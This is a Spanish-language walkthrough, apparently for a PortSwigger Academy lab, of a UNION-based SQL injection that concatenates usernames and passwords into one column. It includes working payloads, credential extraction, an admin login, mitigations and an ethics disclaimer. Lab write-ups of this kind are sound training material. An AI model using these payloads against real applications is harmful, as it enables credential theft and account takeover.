# SQL Injection UNION Attack — Recuperación de múltiples valores en una sola columna
 
## I. Descripción de la vulnerabilidad
 
El filtro por categoría de productos de la aplicación es vulnerable a **inyección SQL** (SQLi). El parámetro `category` se concatena directamente dentro de la consulta `SELECT` sin sanitización ni parametrización, por lo que es posible alterar la lógica de la sentencia e inyectar una consulta `UNION` para extraer datos de otras tablas de la base de datos.
 
La particularidad de este escenario es que, aunque la consulta original devuelve **dos columnas**, solo **una** de ellas es de tipo texto (`string`). Esto impide recuperar el `username` y el `password` en columnas separadas. La técnica consiste en **concatenar ambos campos en una sola columna** usando un separador, para extraer las credenciales de todos los usuarios y autenticarse como `administrator`.
 
- **Tipo:** Inyección SQL (In-band / UNION-based)
- **Parámetro afectado:** `category` (GET)
- **Impacto:** Exfiltración de credenciales de la tabla `users` y toma de control de la cuenta `administrator`.
## II. Tabla de códigos de Referencia

| Marco de Referencia | Código / Identificador | Descripción |
|---------------------|------------------------|-------------|
| **CWE** | CWE-89 | Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection') |
| **MITRE ATT&CK** | T1190 | Exploit Public-Facing Application (Initial Access) |
| **NIST SP 800-53** | SI-10 | Information Input Validation |
| **OWASP Top 10** | A03:2021-Injection | Categoría principal de vulnerabilidades de inyección, enfocada en la extracción indebida de datos de tablas cruzadas mediante consultas `UNION`. |
| **OWASP WSTG** | WSTG-INPV-05 | Testing for SQL Injection |
| **SANS IR** | Identificación / Detección | Fase del SANS Incident Handlers Handbook orientada al análisis de respuestas anómalas y payloads inyectados con queries reflectivas para la exfiltración de tablas de sistema (`users`). |

## III. Detección y explotación paso a paso
 
### Paso 1. Determinar el número de columnas de la consulta
 
1. Interceptar la petición del filtro de categoría con Burp Suite (Proxy → enviar a Repeater).
2. Incrementar el índice en `ORDER BY` hasta provocar un error, para contar las columnas.
```sql
'+ORDER+BY+1--
'+ORDER+BY+2--
'+ORDER+BY+3--      -- Error: la consulta usa 2 columnas
```
![Verificación de error](./img/error.jpg)
 
3. Confirmar el número con `UNION SELECT`:
```sql
'+UNION+SELECT+NULL,NULL--
```
 
![Verificación del número de columnas](img/paso1-order-by.png)
 
### Paso 2. Identificar qué columna admite datos de tipo texto
 
1. Reemplazar cada `NULL` por un valor de texto para detectar la columna compatible con `string`.
```sql
'+UNION+SELECT+'a',NULL--
'+UNION+SELECT+NULL,'a'--   -- Columna 2 admite texto
```
 
2. La respuesta que **no** genera error de tipo indica la columna útil para la exfiltración.
![Identificación de columna de texto](img/paso2-columna-texto.png)
 
### Paso 3. Recuperar múltiples valores en una sola columna
 
1. Dado que solo una columna admite texto, **concatenar** `username` y `password` con un separador (`~`) en esa única columna.
```sql
'+UNION+SELECT+NULL,username+||+'~'+||+password+FROM+users--
```
 
2. En la respuesta, localizar las credenciales de todos los usuarios con el formato `usuario~contraseña`.
3. Extraer la contraseña del usuario `administrator`.
![Credenciales exfiltradas](img/paso3-credenciales.png)
 
### Paso 4. Autenticación como administrador
 
1. Ir al formulario de login de la aplicación.
2. Iniciar sesión con el usuario `administrator` y la contraseña obtenida en el Paso 3.
3. Verificar el acceso privilegiado → **lab resuelto**.
![Sesión como administrator](img/paso4-login-admin.png)
 
## IV. Mitigación
 
1. **Consultas parametrizadas (prepared statements):** nunca concatenar entrada del usuario en la sentencia SQL; usar parámetros vinculados.
2. **Validación y saneamiento de entradas:** aplicar listas blancas para parámetros con valores esperados (p. ej. categorías permitidas).
3. **Principio de menor privilegio:** la cuenta de base de datos de la aplicación no debe tener permisos innecesarios sobre tablas sensibles como `users`.
4. **Almacenamiento seguro de credenciales:** nunca guardar contraseñas en texto plano; usar funciones de hashing fuerte con salt (bcrypt, Argon2).
5. **Manejo seguro de errores:** evitar que los mensajes de error expongan estructura de la consulta o de la base de datos.
6. **WAF y monitoreo:** desplegar un firewall de aplicaciones web y registrar/alertar patrones de inyección.
## ⚠️ Aviso de Responsabilidad y Ética (Disclaimer)
 
> [!CAUTION]
> **ADVERTENCIA DE SEGURIDAD:** El contenido de este repositorio tiene fines **estrictamente educativos y de investigación**. El uso de estas técnicas sin autorización es ilegal.
 
Como profesional en formación en el área de la ciberseguridad, es mi responsabilidad subrayar los siguientes puntos:
 
* **Entornos Controlados:** Todas las pruebas de concepto (PoC) documentadas aquí se han realizado en laboratorios autorizados (**PortSwigger Academy**) y entornos locales diseñados específicamente para este fin.
* **Autorización Explícita:** Nunca se debe ejecutar ninguna técnica de inyección o escaneo sobre sistemas, redes o aplicaciones sin la **autorización previa, explícita y por escrito** de los propietarios de dichos activos.
* **Marco Legal:** El uso no autorizado de estas técnicas en sistemas reales constituye un delito informático bajo las leyes internacionales y locales. El acceso no autorizado a sistemas de procesamiento de datos es punible por ley.
---
 
> [!IMPORTANT]
> *"La seguridad es un proceso de construcción, no de destrucción. Mi objetivo es identificar vulnerabilidades para fortalecer las defensas y proteger la integridad de los datos de los usuarios."*
 
---
 
